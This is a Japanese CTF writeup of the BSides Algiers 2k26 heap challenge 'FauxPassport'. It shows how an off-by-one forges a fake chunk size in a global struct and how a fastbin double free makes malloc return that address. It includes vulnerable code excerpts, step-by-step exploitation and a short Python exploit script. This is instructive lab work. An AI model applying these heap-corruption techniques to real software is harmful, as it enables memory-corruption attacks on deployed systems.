---
title: "1 バイトのはみ出しから攻める｜BSides Algiers 2k26 FauxPassport writeup"
slug: bsides-2k26-faux-passport
date: 2026-12-19
kind: writeup
field: security
summary: "glibc 2.23 のヒープの問題。1 バイトのはみ出しでグローバル変数の中に偽のチャンクの size を作り、fastbin の二重解放でそこを malloc に返させて、cleared を 0x1337 に書き換えるまでの記録。"
comment: "1 バイトのはみ出しで偽のチャンクを作れるのが古い glibc の怖さ。fastbin の二重解放、久しぶりに手で追った。"
draft: true
status: "⏳ 2027/01/16 公開予定"
queue: 31
---

BSides Algiers 2k26 CTF の pwn の問題「FauxPassport」の writeup。1 バイトのはみ出しで偽のチャンクを作り、fastbin の二重解放でそこを確保する。

> Welcome to the Algerian borders!
> I was about to pass, but the security stopped me: "Not so **FAST**!"

- 接続先: `nc pwn-fauxpassport.challenges.bsides.shellmates.club 11405`
- 配布物: `chall`（x86-64 ELF、PIE なし）・`main.c`・`libc.so.6`・`ld-linux-x86-64.so.2`
- タグ: pwn, heap, fastbin, off-by-one
- フラグ: `shellmates{0ff_by_0n3_s1gn4tur3_f0rg3d_th3_st4mp}`

## 最初に見たもの

- libc は **glibc 2.23**（`Ubuntu GLIBC 2.23-0ubuntu11.3`）。tcache がまだ無い版で、fastbin の検査がゆるい。
- PIE なしなので、グローバル変数の番地は固定。

```c
char  *bags[MAX_BAGS];        // 0x602140
size_t sizes[MAX_BAGS];       // 0x6020a0

struct {
    char name[8];             // +0x00
    unsigned long stamp;      // +0x08
    char destination[8];      // +0x10
    unsigned long cleared;    // +0x18
} __attribute__((aligned(16))) passport;      // 0x602120
```

メニューは 5 つ。

1. Sign passport（`name` に書く）
2. Show passport
3. Declare bag（`malloc(size)` して中身を書く。`size` は 0x70 まで）
4. Drop bag（`free`）
5. Cross border（`passport.cleared == 0x1337` ならフラグ）

`cleared` を直接書く手段は無い。

## 穴

### (1) 1 バイトのはみ出し（off-by-one）

```c
void sign_passport() {
    printf("Name: ");
    for (int i = 0; i <= 8; i++) {                 // i <= 8 なので 9 回まわる
        if (read(0, &passport.name[i], 1) != 1) break;
        if (passport.name[i] == '\n') {
            passport.name[i] = 0;
            break;
        }
    }
```

`name` は 8 バイトなのに 9 バイト書ける。9 バイト目は `stamp` の最下位バイト。

### (2) 解放したポインターを消さない

```c
void drop_bag() {
    unsigned long idx = get_idx();
    free(bags[idx]);            // bags[idx] = NULL が無い
```

同じ番号を何度でも `free` できる（二重解放）。

## 考え方

`passport` をヒープのチャンクに見立てると、並びがちょうど合う。

| passport | チャンクとして見ると |
|---|---|
| `name[8]` | prev_size |
| `stamp` | **size** |
| `destination[8]` | 利用者の領域の先頭（`malloc` が返す番地） |
| `cleared` | 利用者の領域の 8 バイト目から |

glibc 2.23 の fastbin は、チャンクを取り出すとき「size がその bin の大きさに合っているか」しか見ない。`stamp` を `0x71` にしておけば、`passport` は「0x70 用の fastbin に入っていておかしくないチャンク」に見える。あとは fastbin のつながりの先を `passport` に向ければ、`malloc` が `destination` の番地を返してくれる。

問題文の **FAST** と、構造体に付いている `aligned(16)` がこのヒント。

## 攻め方

1. **偽のサイズを書く。** メニュー 1 で `"A"*8 + "\x71"` をちょうど 9 バイト、**改行なしで**送る。`stamp = 0x71` になる。（9 バイト目に改行を送ると 0 に置き換えられてしまう。）

2. **0x70 のチャンクを 2 つ作る。** bag 0 と bag 1 を大きさ `0x68` で確保する（`malloc(0x68)` のチャンクは 0x70）。

3. **二重解放。** 0 → 1 → 0 の順に `free`。同じものを続けて 2 回 `free` すると glibc が「fastbin の先頭と同じだ」と検知して落とすので、間に別のものを挟む。fastbin は `A → B → A` になる。

4. **つながりの先を書き換える。** bag 2 を `0x68` で確保する（A が返る）。中身の先頭 8 バイトに `0x602120`（`passport` の番地）を書く。A はまだ fastbin にも入っているので、これが A の fd（次のチャンクを指す欄）になる。fastbin は `B → A → passport`。

5. **2 つ取り出す。** bag 3、bag 4 を `0x68` で確保（B と A）。fastbin の先頭が `passport` になる。

6. **`passport` を確保する。** bag 5 を `0x68` で確保。size の検査（`0x71` → 0x70 の bin）を通り、返ってくる番地は `0x602130` = `destination`。中身に `"ALGERIA!"`（8 バイト）+ `p64(0x1337)` を書くと、`cleared = 0x1337`。

7. **メニュー 5。** フラグが出る。

```python
menu(1); ru(b"Name: "); s.sendall(b"A"*8 + b"\x71"); ru(b"Signed.\n")
declare(0, b"a"); declare(1, b"b")
drop(0); drop(1); drop(0)
declare(2, struct.pack("<Q", 0x602120))
declare(3, b"c"); declare(4, b"d")
declare(5, b"ALGERIA!" + struct.pack("<Q", 0x1337))
menu(5)
```

libc の番地を漏らす必要も、シェルを取る必要もない。1 回の接続で通った。

## 実行結果

```
[+] Welcome to Algeria! shellmates{0ff_by_0n3_s1gn4tur3_f0rg3d_th3_st4mp}
```

## 学び

- fastbin の二重解放は「A, B, A の順に free → 確保して fd を書く → 2 回確保 → 次の確保が好きな番地を返す」。glibc 2.23 では、行き先に「それらしい size」があれば通る。
- 1 バイトのはみ出しは、それ単体では小さく見えるが、「偽のチャンクの size を作る」という使い道がある。
- 新しい glibc（2.26 以降）には tcache が入り、2.32 以降は fd が暗号化される（safe-linking）ので、同じ手はそのままでは使えない。配られた libc の版を最初に見るのが大事。
- 6 の確保で `bags[5]` と `sizes[5]` が書かれるが、`passport` とは別の場所なので影響しない。
